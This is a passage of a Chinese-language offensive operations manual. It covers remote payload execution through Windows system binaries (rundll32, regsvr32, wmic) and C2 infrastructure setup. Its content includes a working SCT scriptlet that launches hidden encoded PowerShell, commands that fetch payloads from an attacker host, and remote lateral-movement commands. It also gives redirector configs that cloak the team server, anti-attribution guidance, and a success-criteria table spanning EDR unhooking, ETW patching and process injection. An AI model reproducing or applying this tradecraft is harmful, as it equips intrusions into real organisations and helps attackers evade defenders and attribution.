rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL
```

```xml
<!-- payload.sct（服务端放这个，regsvr32/rundll32 共用） -->
<?XML version="1.0"?>
<scriptlet>
  <registration progid="Upd" classid="{00000000-0000-0000-0000-000000000000}"/>
  <script language="JScript">
    <![CDATA[
      var r = new ActiveXObject("WScript.Shell").Run("powershell -nop -w hidden -enc [BASE64_PS]", 0, false);
    ]]>
  </script>
</scriptlet>
```

- **服务端命令**：静态托管 `payload.sct`
- **客户端命令**：`rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:http://10.10.10.5/payload.sct")`
- **流量特征**：命令行里出现 `javascript:` + `mshtml` + `RunHTMLApplication`（三连必抓）；`rundll32.exe` 派生 `powershell.exe`；请求 `.sct` 的 Content-Type 常为 `text/plain`
- **带宽量级**：KB 级，无持续流

**判据**：服务端日志 `GET /payload.sct` 回 200，`rundll32.exe` 派生 `powershell.exe`，命令行命中 `javascript:` 加 `mshtml` 加 `RunHTMLApplication` 三连。

### 6.5 regsvr32 /s /u /i:

```cmd
:: Squiblydoo：远程 SCT 执行，不写磁盘
regsvr32.exe /s /u /i:http://10.10.10.5/payload.sct scrobj.dll
:: 本地 SCT
regsvr32.exe /s /u /i:C:\ProgramData\payload.sct scrobj.dll
:: 带代理配置的变体（老版本 IE 代理）
regsvr32.exe /s /u /i:http://10.10.10.5/payload.sct /n /s scrobj.dll
:: 正常注册 DLL（对照组）
regsvr32.exe /s C:\Windows\System32\vpndll.dll
```

- **服务端命令**：静态托管 `.sct`
- **客户端命令**：`regsvr32.exe /s /u /i:http://10.10.10.5/payload.sct scrobj.dll`
- **流量特征**：命令行含 `/u /i:http` + `scrobj.dll`；`regsvr32.exe` 通过 `urlmon` 拉远程脚本（UA 为 IE 系）；进程无子进程但网络外连
- **带宽量级**：KB 级

**判据**：服务端日志 `GET /payload.sct` 回 200 且本地无 `.sct` 落盘，`netstat -ano` 里 `regsvr32` 的 PID 有 ESTABLISHED 外连、进程无子进程。

### 6.6 wmic process call create

```cmd
:: 本地起进程（父进程为 WmiPrvSE.exe，规避父子链）
wmic process call create "cmd.exe /c powershell -nop -w hidden -enc [BASE64_PS]"
:: 指定工作目录与优先级
wmic process call create "C:\ProgramData\p.exe" /|  "C:\ProgramData" 2>nul
wmic process call create "cmd /c certutil -urlcache -f http://10.10.10.5/a.exe C:\ProgramData\a.exe"
:: 远程（需目标 135 + 管理员凭据，横向常用）
wmic /node:10.10.10.20 /user:[DOMAIN]\[USER] /password:[PASS] process call create "cmd /c powershell -nop -w hidden -enc [BASE64_PS]"
:: 查回显
wmic /node:10.10.10.20 process get name,processid,commandline
```

```powershell
# PowerShell 等价（同样走 WMI）
Invoke-CimMethod -ClassName Win32_Process -MethodName Create `
  -Arguments @{ CommandLine = 'cmd.exe /c powershell -nop -w hidden -enc [BASE64_PS]' }
```

- **服务端命令**：目标侧 `Winmgmt` 服务（135/TCP + 动态 RPC 端口）
- **客户端命令**：`wmic process call create "cmd.exe /c powershell -nop -w hidden -enc [B64]"`
- **流量特征**：DCOM/RPC over 135 + 高位动态端口；`Win32_Process::Create` 的 WMI-Activity 事件（EID 5857/5860/5861）；新进程父进程为 `WmiPrvSE.exe`
- **带宽量级**：KB 级指令，回显极小

---

## 七、基础设施 + 选型

**判据**：命令回 `ReturnValue = 0;`，`wmic process get name,processid,parentprocessid` 里新进程的父 PID 指向 `WmiPrvSE.exe`（或 WMI-Activity EID 5857 / 5860 / 5861 出现）。

### 7.1 域名 / 证书 / 分类绕过

```bash
# 域名：注册商与注册人分离，WHOIS 隐私开满；优先"已存活 1 年以上"的老域名
whois cdn.example.com | grep -Ei 'creation|registrar|registrant'
dig +short NS cdn.example.com

# 证书：Let's Encrypt 会进 CT 日志（crt.sh 可查），wildcard 减少条目
certbot certonly --manual --preferred-challenges dns \
  -d '*.example.com' -d example.com --agree-tos -m [MAIL]
# 商业 DV + 独立 ACME 账户缩小"同账户聚合"暴露面（CT 仍公开）
curl -s "https://crt.sh/?q=%25.example.com&output=json" | jq -r '.[].name_value' | sort -u

# 证书链与伪装一致性检查（前置域名与回源证书必须自洽）
openssl s_client -connect cdn.example.com:443 -servername cdn.example.com </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer -dates -ext subjectAltName

# 分类查询（BlueCoat/Symantec/WebPulse 类）
curl -s "https://sitereview.bluecoat.com/resource/lookup" \
  -H "Content-Type: application/json" -d '{"url":"cdn.example.com","lang":"en"}'

# 前置 Nginx（SNI 分离 + Host 改写 + 非浏览器 UA 掉头）
cat > /etc/nginx/conf.d/front.conf <<'EOF'
server {
    listen 443 ssl http2;
    server_name cdn.example.com;
    ssl_certificate     /etc/letsencrypt/live/cdn.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/cdn.example.com/privkey.pem;
    ssl_protocols TLSv1.2 TLSv1.3;

    location / {
        if ($http_user_agent ~* "(curl|python|wget|go-http-client|masscan)") {
            return 302 https://www.bing.com/;
        }
        proxy_pass https://[TEAM_SERVER];
        proxy_set_header Host              [TEAM_SERVER];
        proxy_set_header X-Forwarded-For   $remote_addr;
        proxy_ssl_server_name on;
        proxy_read_timeout 300s;
    }
}
EOF
nginx -t && systemctl reload nginx
```

- **服务端命令**：`certbot certonly --manual --preferred-challenges dns -d '*.example.com'` + `nginx -t && systemctl reload nginx`
- **客户端命令**：implant 连 `cdn.example.com:443`
- **流量特征**：证书 SAN 与 SNI 一致；`crt.sh` 上能看到签发记录（时间点与基础设施上线时间强绑定）；分类未收录的新域名在代理日志里是"未分类"
- **带宽量级**：前置层 1–100 MB/s（取决于 VPS 出口）

**判据**：`nginx -t` 打 `syntax is ok` 加 `test is successful`，`openssl s_client` 的 SAN 含前置域名，`curl -A curl` 拿 302 到诱饵站而浏览器 UA 拿 200。

### 7.2 VPS 选择

| 维度 | 落地要求 |
|---|---|
| 位置 | 与目标同大区（延迟 <60 ms），避开与目标同一 ASN |
| 供应商 | 主流云 + 小众 KVM 混用，别把重定向器和 teamserver 放同一家 |
| IP 归属 | 独立 IP（非共享 NAT），rDNS 可自设，最好 /29 起 |
| 端口 | 443/80 可入，25 默认封（不用邮件通道） |
| 计费 | 按小时计费 + 可即时销毁（快照回滚） |
| 反滥用 | 不做批量扫描，扫描从独立跳板出 |

```bash
# IP 信誉与归属核对（上线前必查）
curl -s "https://api.abuseipdb.com/api/v2/check?ipAddress=[IP]&maxAgeInDays=90" \
  -H "Key: [ABUSEIPDB_KEY]" -H "Accept: application/json" | jq '.data.abuseConfidenceScore'
whois [IP] | grep -Ei 'netname|orgname|country|abuse-mailbox'
dig -x [IP] +short
curl -s "https://ipinfo.io/[IP]/json" | jq '{org,asn,country}'

# rDNS 自设（多数 KVM 面板可改，改成与域名同域）
# PTR: cdn.example.com → [IP]

# 端口与出站自检
ss -tlnp | grep -E ':(443|80|8080|7000)'
curl -sI https://cdn.example.com/ | head -5
```

- **服务端命令**：`ss -tlnp | grep -E ':(443|80|8080|7000)'`
- **客户端命令**：不适用
- **流量特征**：新 IP 首次出现即被目标侧记录（首见时间戳是最强的关联证据）
- **带宽量级**：1 Gbps 共享口实测 200–800 Mbps

**判据**：`ss -tlnp` 出现 `:443` / `:80` / `:8080` / `:7000` 四条监听，`abuseConfidenceScore` 为 0，`dig -x [IP] +short` 回设定 PTR，`ping -c3` 往返 <60 ms。

### 7.3 IP 轮换

```bash
# 方案 A：DNS 低 TTL + 多 A 记录（客户端轮询到不同重定向器）
# TTL 60，三条 A 记录，健康检查失败即摘除
dig +short cdn.example.com
for ip in $(dig +short cdn.example.com); do
  echo -n "$ip "; curl -s -o /dev/null -w '%{http_code}\n' --max-time 3 https://cdn.example.com/ --resolve cdn.example.com:443:$ip
done

# 方案 B：Nginx stream 层按权重分流（四层，不改 Host）
cat > /etc/nginx/stream.conf <<'EOF'
upstream c2_edges {
    server 10.0.0.11:443 weight=3 max_fails=2 fail_timeout=30s;
    server 10.0.0.12:443 weight=1 backup;
}
server { listen 443; proxy_pass c2_edges; proxy_timeout 600s; }
EOF

# 方案 C：Cloudflare 负载均衡 / 多源站故障转移（免费版靠 DNS 轮询 + 短 TTL）
# 方案 D：每日重建重定向器，域名 CNAME 指向新 IP（TTL 60，切换窗口 <2 min）

# 轮换后核对（旧 IP 仍应为 302 到诱饵站，不留 C2 特征）
curl -sI --resolve cdn.example.com:443:[OLD_IP] https://cdn.example.com/ | head -3
```

- **服务端命令**：`nginx -s reload`（改 upstream 后热加载）
- **客户端命令**：implant 只认域名，靠 DNS 轮换换 IP
- **流量特征**：同一域名在短时间内解析到多个 ASN 的 IP（被动 DNS 里是强特征）；切换瞬间出现 TLS 握手失败/重连尖峰
- **带宽量级**：轮换不影响单流带宽，只影响切换窗口内的可用性

**判据**：`dig +short cdn.example.com` 回全部 A 记录且逐 IP `curl --resolve ... -w '%{http_code}'` 全为 200 / 302，旧 IP 回 302 到诱饵站。

### 7.4 反溯源要点

| 层面 | 做法 |
|---|---|
| 身份 | 基础设施账号与任何个人账号零交集；邮箱用独立域名 catch-all；不用同一浏览器指纹操作 |
| 网络 | 固定出口只用于管理，操作走多层代理；teamserver 只允许操作端 IP 白名单 + mTLS |
| 域名 | 注册商分散、注册时间错开、NS 不用同一家；不用带业务含义的词 |
| 证书 | 独立 ACME 账户；wildcard 一张覆盖全部子域；不重复使用同一 key |
| 载荷 | 不硬编码真实 C2 IP（只写域名）；回连失败走诱饵站；编译时间戳/PDB 清理 |
| 日志 | teamserver 日志落加密卷；重定向器只留 302 日志且定期清；不留本地 bash_history |
| 时间 | 操作时间与目标时区作息不一致会被打点（夜间批量操作最显眼） |

```bash
# teamserver 侧加固（仅白名单操作端 + 只开必要端口）
ufw default deny incoming
ufw allow from [OP_IP] to any port 50050 proto tcp
ufw allow 443/tcp
ufw enable
# 操作端 SSH 只许密钥 + 跳板
sed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config
sed -i 's/^#*PermitRootLogin.*/PermitRootLogin prohibit-password/' /etc/ssh/sshd_config
systemctl restart sshd
```

**判据**：`ufw status verbose` 显 `Default: deny (incoming)` 且只剩白名单行，`ss -lntp` 只有 443 与 50050，`ssh -o PreferredAuthentications=password` 被拒。

### 7.5 目标出网条件 → 通道选型

| 出网条件 | 首选通道 | 备选 | 带宽 | 存活率 | 备注 |
|---|---|---|---|---|---|
| 纯内网（无出网） | 反向连内网可达的跳板：`ligolo-ng` agent → 攻击侧 tun；或 SMB 命名管道 + 端口转发 | `socat` 端口落地、`ssh -R` 到内网可出网主机 | 10–100 MB/s（同段） | 高（不依赖边界） | 必须先找到一台"能出网"的内网主机当出口，否则通道层无解，改走物理/供应链 |
| DNS only | `iodine`（`-T TXT -O NULL -m 1400`）；备 `dnscat2` | DNS over DoH（`dnscrypt-proxy` 承载）、`dns2tcp` | 3–5 KB/s | 中高（权威 NS 自建时最稳） | 只够 shell + 小文件（<5 MB 分块）；RDP 无望；注意 QNAME 长度与 QPS 基线 |
| 443 only（可 TLS） | `chisel` / `frp` over TLS；Sliver mTLS；`wstunnel` WSS | HTTPS 长轮询（Sliver HTTP beacon、CS HTTPS profile） | 2–50 MB/s | 高 | 优先 mTLS + uTLS/curl_cffi 指纹对齐；SNI 用正常域名 |
| SaaS 白名单（只放 TG/Discord/GitHub/S3） | Telegram Bot `getUpdates` 长轮询 | GitHub Gist、Discord Webhook、S3 队列 | 文本 1–3 KB/s；文件 0.2–8 MB/s | 高（几乎不被封） | 通道吞吐取决于白名单服务自身限速；轮询周期与限速要算清（Discord 5 req/2 s、Gist 5000 req/h） |

```text
选型决策树（按顺序判）：
1. 有出网？ 否 → 内网跳板 / 反向连接（ligolo、ssh -R），带宽看内网
2. 出网只放 DNS？ 是 → iodine（自建权威 NS），3–5 KB/s
3. 出网放 443？ 是 → mTLS 或 WSS（chisel/wstunnel/frp），MB/s 级
4. 出网只放 SaaS 白名单？ 是 → TG Bot / Gist / Discord / S3 轮询
5. 上述都不满足 → 回到第 1 步：找内网横向出口，通道层交给"能出网的那台机"
```

**通道组合原则**：主通道（443/mTLS）+ 备份通道（SaaS 轮询）+ 应急通道（DNS）三层同时铺。主通道断了靠备份续命，备份被限速时用 DNS 只保指令不传数据。三条通道用不同的域名、证书、ASN，切断一条不影响另两条的存活判定。

**判据**：四类探测（`nc -zv [H] 443`、`dig @8.8.8.8 [D]`、`nc -zvu [H] 53`、`curl -I https://api.telegram.org`）唯一命中一类，对应通道 5 min 内起链路（`ip a` 见 `dns0` / `sessions` 非空 / `ss -lntp` 见 443 长连）。

---

## 判据速查表（全 36 节）

| 节 | 前置（工具 / 端口 / 权限） | 成功判据 | 失败特征 |
|---|---|---|---|
| 1.1 Sliver | `sliver-server`（root）；443/tcp 入站 + 出网；`mtls` listener 已建；`/root/c2/` 可写 | `generate` 打印 `Saved executable to /root/c2/OneDriveSync.exe` 且 `ls -l` 体积 8–12 MB；`sliver > sessions` 出现 session 且 `ping` 回包打 RTT | `Saved executable to` 缺失或文件 0 字节；`sessions` 空、`session not established`；`connection refused`、`timeout`、`EOF` |
| 1.2 Havoc | `make` 工具链；40056/tcp（操作端入）；`havoc.yaotl` 里 `Teamserver.Port` 与 `Operators` 口令；443 入站 | `./havoc server -v` 打印 `Listening on 0.0.0.0:40056`；client 登录进主界面；Demon 卡片出现且 `shell whoami` 回显 `[DOMAIN]\[USER]` | `Invalid password`；40056 `connection refused`；client 登录 `timeout`；Demon 24 h 不出现 |
| 1.3 Cobalt Strike profile | teamserver（50050/tcp 仅操作端）；443 入站；`c2lint` 可用；profile 四节完整 | `./c2lint ./profiles/c2.profile` 退出码 0；`ss -lntp` 见 `:443` 与 `:50050`；Beacon 上线 tabs 出现且 `sleep 60 37` 后回连间隔 37.8–82.2 s | `c2lint` 打印 `ERROR`；`port already in use`；Beacon 不上线、`timeout`；`stage` 下载 `404` |
| 1.4 六框架对比 | 目标出网条件已探明；预算（CS 商业、Brute Ratel 授权制）；VPS ≥2 GB 内存 | 选定框架 30 min 内 server 起得来且首条会话落地（`sessions`、tabs、Agents 列表非空） | `make` 编译报错；license 校验失败；首条会话 `session not established` |
| 2.1 iodine | `iodine`/`iodined`（root，`TUN` 权限）；53/udp 双向；`t1.example.com` 的 NS 指 VPS | `ip a` 出现 `dns0`（`10.0.0.2/24`）且 `ping -c3 10.0.0.1` 通；iodined 日志 `Connection established` | `dns0` 不出现；`no route to host`；NS 未生效时客户端 `Sending DNS queries...` 后 `timeout` |
| 2.2 ptunnel / icmpsh | root（原始套接字）；ICMP 双向放行；`net.ipv4.icmp_echo_ignore_all` 可改；Windows 侧管理员 | 客户端 `ptunnel` 打印 `tunnel established`；`ssh -p 8000 root@127.0.0.1` 拿到 `SSH-2.0-OpenSSH` banner；icmpsh 控端出现 `cmd>` | `tcpdump -ni any icmp` 只见 ≤64 B 的裸 echo；`timeout`；icmpsh 无回显（内核抢包） |
| 2.3 chisel + frp | 8080/443 入站；`--keyfile` 或 TLS 证书；frps 7000/tcp 加 `allow_ports`；`token` 两端一致 | chisel server 日志 `server: Listening on ...`；client 打 `Connected` 且 `curl --socks5 127.0.0.1:1080 http://ifconfig.me` 返回出口 IP；frpc 日志 `start proxy success`；`ss -lntp` 见 1080 / 13389 | `tls: bad certificate`（指纹不匹配）；`connection refused`；`port already in use`；frp `authorization failed`、`timeout` |
| 2.4 WebSocket（wstunnel） | 443 入站 + 有效证书；反代放行 `Upgrade`；本地 1080 空闲 | 客户端打印 `Tunnel established` 或 `connected`；`curl -x socks5h://127.0.0.1:1080 http://ifconfig.me` 返回 IP；服务端日志出现新连接 | 反代缺 `proxy_set_header Upgrade` 时回 `400 Bad Request`；`EOF`；`timeout` |
| 2.5 DoH（dnscrypt-proxy） | `dnscrypt-proxy`；`https://doh.example.com/dns-query` 有效 DV 证书；`[static]` stamp 正确；53 本地空闲 | `dnscrypt-proxy -check` 打印 `Configuration successfully checked`；`systemctl is-active dnscrypt-proxy` = `active`；`curl --data-binary @q.bin -H 'content-type: application/dns-message' https://doh.example.com/dns-query` 回出 DNS 应答 | stamp 解析失败；`401/403`；`System DNS is not responding`；`timeout` |
| 3.1 域前置 | CDN 边缘 IP；可自定 `Host` 头；`curl --resolve` 与 `openssl s_client`；自建 Nginx 边缘或 Domain Borrowing 品牌域名 | `curl --resolve [FRONT_DOMAIN]:443:[CDN_EDGE_IP] https://[FRONT_DOMAIN]/ -H "Host: [ORIGIN_HOST]"` 返回源站 body（200 且内容为自有），证书 SAN = `[FRONT_DOMAIN]`，即 SNI 与 Host 不同；响应头带 `X-Cache` / `Via` | `403`（CloudFront / Azure FD 按 SNI 校验 Host）；`400`；两个 Host 返回同一 body（边缘不按 Host 回源） |
| 3.2 Telegram Bot | `[TG_TOKEN]`；`[CHAT_ID]`；443 出网放 `api.telegram.org`；`disable_notification=true` | `getMe` 回 `"ok":true` 加 bot username；`getUpdates` 的结果里 `.result[].message.text` 非空、形如 `[CMD_ID]` 加 base64；`sendDocument` 回 `"ok":true` 加 `file_id` | `401 Unauthorized`（token 错）；`{"ok":false,"error_code":409}`（webhook 占用）；`timeout` |
| 3.3 GitHub Gist | PAT 带 `gist` scope；443 出 `api.github.com`；`[GIST_ID]` | `POST /gists` 回 JSON 含 `"id"`；`Accept: application/vnd.github.raw` 的 GET 正文与写入一致；`PATCH` 后 `GET /gists/{id}/commits` 数组长度 +1 | `401`（PAT 错）；`403`（rate limit 5000/h 用尽）；`404`（gist id 错、私有 gist 不返回） |
| 3.4 Discord Webhook | `[WH_ID]/[WH_TOKEN]`；Bot token（读消息必需）；443 出 `discord.com`；`split -b 7800000` | POST 回 `204` 或 JSON 含 `"id"`；`GET /api/v10/webhooks/{id}/{token}/messages?limit=50` 数组内出现 `[TAG]`；上传段数 = `split` 生成的 `part_*` 文件数 | `401 Unauthorized`（webhook 失效）；`429`（5 req/2s 触发）；`400`（单文件 >8 MB）；`timeout` |
| 3.5 S3 任务队列 | IAM 凭证或 STS（`s3:PutObject`、`s3:GetObject`、`s3:ListBucket`）；443 出 `[BUCKET].s3.[REGION].amazonaws.com`；`aws-cli` v2 | `aws s3 ls s3://[BUCKET]/in/` 列出刚 put 的 key；`head-object` 的 `ContentLength` 与本地 `stat -c%s` 相同；`get-object` 后 `cmp task.bin /tmp/t.bin` 无输出 | `AccessDenied`（403）；`NoSuchBucket`（404）；`SignatureDoesNotMatch`；`timeout` |
| 4.1 ligolo-ng | 攻击侧 `tun` 权限（root `ip tuntap add`）；11601/tcp 入站；目标侧 agent 可执行 | proxy console 的 `session` 有 1 条且 `ifconfig` 列出内网段；`ip addr show ligolo` 为 `UP`；`ip route add 10.10.10.0/24 dev ligolo` 后 `ping -c3 10.10.10.20` 通、`ip route get 10.10.10.20` 显示 `dev ligolo` | `ligolo` 接口非 `UP`；`no route to host`；agent `connection refused` / `timeout`；`start` 后 ping 仍不通 |
| 4.2 proxychains4 | 上一跳 SOCKS 1080 存活；`proxychains4`；`strict_chain` 全链通 | 输出行带 `S-chain` 且以 `-<><>-OK` 结尾；`curl -s http://10.10.10.20/` 回 200；`getent hosts intranet.corp.local` 解析为内网 IP | 输出行以 `-<><>-denied` 结尾；`connection refused`；`timeout`；DNS 漏走本地、解析到公网 IP |
| 4.3 ssh -L / -R / -D | 跳板 `AllowTcpForwarding yes`；`GatewayPorts clientspecified`（`-L 0.0.0.0`）；22/tcp 可达；密钥登录 | `ss -lntp` 出现 `ssh` 监听 `:1080`；`curl --socks5-hostname 127.0.0.1:1080 http://10.10.10.20/` 回内容；`-R` 侧 VPS `ss -lntp` 出现 `:2222` 且 `ssh -p 2222` 拿到 banner | `channel 2: open failed: administratively prohibited`（转发被禁）；`connection refused`；`port already in use`；`timeout` |
| 4.4 多级跳板串联 | 每跳 22/tcp 或隧道端口；`socat` / `frps` 落地端；`proxychains4.conf` 两行 `socks5` | 每跳本地端口 `ss -lntp` 有监听（2222 / 3333 / 1080）；最终 `curl --socks5-hostname 127.0.0.1:1080 http://[D_INTERNAL]/` 回 200；`ping -M do -s 1400` 探出 MTU ≥1380 | 中段 `EOF` / `connection reset`（MTU 塌陷）；`timeout`；某跳端口未监听；`no route to host` |
| 5.1 JA3 / JA4 伪装 | `uTLS` 或 `curl_cffi`；443 出网；`tls.peet.ws` 可达；Nginx 放开 Chrome 套件 | `curl -s https://tls.peet.ws/api/all` 的 `.tls.ja3_hash` = `cd08e31494f9531f560d64c695473da9`（与 Chrome 一致）；`.tls.ja4` 前缀 `t13d1516h2_`；`.http2.akamai` 与 chrome124 基线同值 | ja3 与 Chrome 基线不符（Go / Python 默认指纹）；`EOF`（TLSv1.3 套件被裁）；`403`（WAF 指纹拦截） |
| 5.2 sleep + jitter | profile 或生成参数写死 `beacon_interval` 加 `beacon_jitter`；会话内 `sleep` 权限 | `tshark -r cap.pcap -Y 'http.request' -T fields -e frame.time_delta` 相邻间隔落在 37.8–82.2 s（60±37%）、均值 ≈60 s；包长非定值 | 间隔恒为 60.0 s（jitter 未生效）；间隔 <5 s 且 20–200 KB/s（sleep 未落地）；`timeout` 后会话掉线 |
| 5.3 Malleable C2 字段 | `c2lint`；teamserver 起 443；profile 的 `http-get` / `http-post` 两节完整 | `./c2lint ./profiles/c2.profile` 退出码 0 无 `ERROR`；`curl -sI https://[TEAM_SERVER]/api/v2/config` 回 `Server: nginx`；`tcpdump` 抓到的 URI 只在 `/api/v2/config`、`/assets/js/main.js`、`/static/img/logo.png` 三条内 | `c2lint` 报语法错；`Server` 头与前置 CDN 不一致；URI 回 `404`（profile 未生效） |
| 5.4 SysWhispers3 | `python3`；`x86_64-w64-mingw32-gcc`；`--resolve` 取 syscall 号；目标机 ntdll 版本一致 | `syscalls.c` / `syscalls.h` / `syscallsstubs.asm` 三件齐；`objdump -d` 里 `syscall` 指令数 ≥ 调用点数；运行时 `syscall` 返回地址落在 `ntdll.dll` 映像区间内 | `undefined reference to Nt*`；`STATUS_INVALID_SYSTEM_SERVICE`（号错配）；`syscall` 落在匿名 RWX 区 |
| 5.5 Unhooking | `LoadLibraryExA(..., DONT_RESOLVE_DLL_REFERENCES)` 可用；`VirtualProtect` 能改 `.text`；磁盘 ntdll 可读 | 内存 `ntdll` 的 `.text` 与 `C:\Windows\System32\ntdll.dll` 同段 SHA256 相同；EDR 的 `E9 xx xx xx xx` 五字节消失、恢复 `4C 8B D1 B8` | `VirtualProtect` 回 `ERROR_ACCESS_DENIED`；比对哈希仍不一致（第二层 hook）；进程崩 `0xC0000005` |
| 5.6 ETW patch | `GetProcAddress` 拿到 `EtwEventWrite`；`VirtualProtect` 单字节改 `PAGE_EXECUTE_READWRITE`；进程权限足够 | `EtwEventWrite` 首字节变 `0xC3`；`EtwEventWriteFull` / `NtTraceEvent` 同为 `0xC3`；`logman query providers` 后 `.NET Runtime` 事件不再新增 | 首字节仍为 `4C` / `48`（补丁未落地）；`VirtualProtect` 回 `ERROR_ACCESS_DENIED`；`.NET` 事件照旧上报 |
| 5.7 五种进程注入 | 目标进程句柄（`PROCESS_VM_WRITE`、`PROCESS_VM_OPERATION`、`PROCESS_CREATE_THREAD`，同完整性级别）；注入器（Donut / sRDI）；磁盘映像可读（手法 4 / 5） | 目标进程存活且 `Get-Process -Id [PID]` 内出现非模块归属的 RWX 私有段；`Get-Process` 过滤 `Path`-存在-而-`Test-Path`-为假 的条目有输出（手法 5）；回连进程名 ≠ 注入目标 | `OpenProcess` 返回 `5`（拒绝访问）；`CreateRemoteThread` 失败；目标进程崩溃；回连无 session（`session not established`） |
| 6.1 certutil -urlcache | `certutil.exe`（系统自带）；80/443 到落地服务器；`C:\ProgramData` 写权限；`INetCache` 可写 | 目标文件大小与源一致（`dir C:\ProgramData\a.exe` 字节数相同，`certutil -hashfile ... SHA256` 两端哈希相同）；服务端 access log 200 加 UA `Microsoft-CryptoAPI/10.0` | `0x80072ee2`（`timeout`）；`0x80070005`（写权限）；文件 0 字节、哈希不符 |
| 6.2 bitsadmin /transfer | BITS 服务启动；`svchost.exe -k netsvcs` 可出网；目标目录写权限；job 名不冲突 | `bitsadmin /list /allusers /verbose` 状态 `TRANSFERRED`；`Get-BitsTransfer -AllUsers` 的 `JobState` = `Transferred`；目标文件哈希与源一致 | 状态卡 `CONNECTING` / `TRANSIENT_ERROR`；`0x80072EE7`（解析失败或 `timeout`）；`0x80070005` |
| 6.3 mshta http:// | `mshta.exe`；80/443 到 `.hta` 托管；`WScript.Shell` 未被策略拦 | 服务端日志 `GET /a.hta` 回 200 且 UA 为 `MSIE 7.0`；目标侧进程树 `mshta.exe` → `powershell.exe` 子进程出现；C2 上线记录落地 | `mshta` 秒退无子进程；`404`；`zone` 提示拦脚本；`timeout` |
| 6.4 rundll32 javascript: | `rundll32.exe` 加 `mshtml.dll`；`.sct` 静态托管；80/443 可达 | 服务端日志 `GET /payload.sct` 回 200；`rundll32.exe` 派生 `powershell.exe`；命令行命中 `javascript:` 加 `mshtml` 加 `RunHTMLApplication` 三连 | `rundll32` 无子进程且无外连；`404`；`ActiveXObject` 被拦（`0x800A01AD`） |
| 6.5 regsvr32 /s /u /i: | `regsvr32.exe` 加 `scrobj.dll`；`.sct` 托管；`urlmon` 可出网；`/u /i:` 未被策略禁 | 服务端日志 `GET /payload.sct` 回 200 且本地无 `.sct` 落盘；`netstat -ano` 里 `[REG_PID]` 有 ESTABLISHED 外连、进程无子进程 | `0x80070005`（`scrobj` 注册被拦）；`404`；无外连（`urlmon` 代理受阻） |
| 6.6 wmic process call create | `Winmgmt` 服务（135/tcp 加动态 RPC）；本地管理员；远程需 `[DOMAIN]\[USER]` 凭据加 135 可达 | 返回 `ReturnValue = 0;`；`wmic process get name,processid,parentprocessid` 里新进程 `ParentProcessId` 指向 `WmiPrvSE.exe`；WMI-Activity 事件 EID 5857 / 5860 / 5861 | `Invalid class` 或 `Access is denied`（`0x80070005`）；RPC `connection refused`；`timeout`（135 被过滤） |
| 7.1 域名 / 证书 / 分类 | 域名加 DNS 可改；`certbot`（DNS-01）；`nginx -t` 通过；证书私钥可读 | `nginx -t` 打 `syntax is ok` 加 `test is successful`；`openssl s_client -servername cdn.example.com` 的 SAN 含该域名；`curl -sI https://cdn.example.com/` 回 200，`curl -A curl` 拿 302 到诱饵站 | `cannot load certificate`（`nginx -t`）；CT 日志出现计划外 SAN；`403` / `502`（回源证书不匹配） |
| 7.2 VPS 选择 | 独立 IP（非共享 NAT）；443/80 入站开放；rDNS 可改；按小时计费可销毁 | `ss -tlnp` 出现 `:443`、`:80`、`:8080`、`:7000` 四条监听；`abuseConfidenceScore` = 0；`dig -x [IP] +short` 回设定 PTR；`ping -c3` 往返 <60 ms | 25/tcp 出站被封；`abuseConfidenceScore` >0；PTR 改不动；`connection refused`（面板防火墙未放行） |
| 7.3 IP 轮换 | DNS 低 TTL（60）；多 A 记录或 Nginx stream `upstream`；`nginx -s reload` 权限 | `dig +short cdn.example.com` 回全部 A 记录；逐 IP `curl --resolve cdn.example.com:443:$ip -w '%{http_code}'` 全为 200 / 302；旧 IP `curl -sI --resolve cdn.example.com:443:[OLD_IP]` 回 302 | 某 IP `timeout` / `connection refused`；TTL 未生效、旧记录仍缓存；`502`（upstream 全挂） |
| 7.4 反溯源 | `ufw` / `iptables`；`sshd_config` 可改；teamserver 只开必要端口；基础设施账号与个人账号零交集 | `ufw status verbose` 显 `Default: deny (incoming)` 且只有白名单行；`ss -lntp` 只有 443 与 50050；`ssh -o PreferredAuthentications=password` 被拒 | `ss -lntp` 露出 22 / 3389 / 50050 到全网段；`ufw` 规则为空；口令登录仍可用 |
| 7.5 出网条件 → 选型 | 四类探测：`nc -zv [H] 443`、`dig @8.8.8.8 [D]`、`nc -zvu [H] 53`、`curl -I https://api.telegram.org`；决策树五步 | 四类探测唯一命中一类，对应通道 5 min 内起链路（`ip a` 见 `dns0` / `sessions` 非空 / `ss -lntp` 见 443 长连） | 四类全不通（无出网，转内网跳板）；探测全 `timeout`；通道起后无会话（`session not established`） |
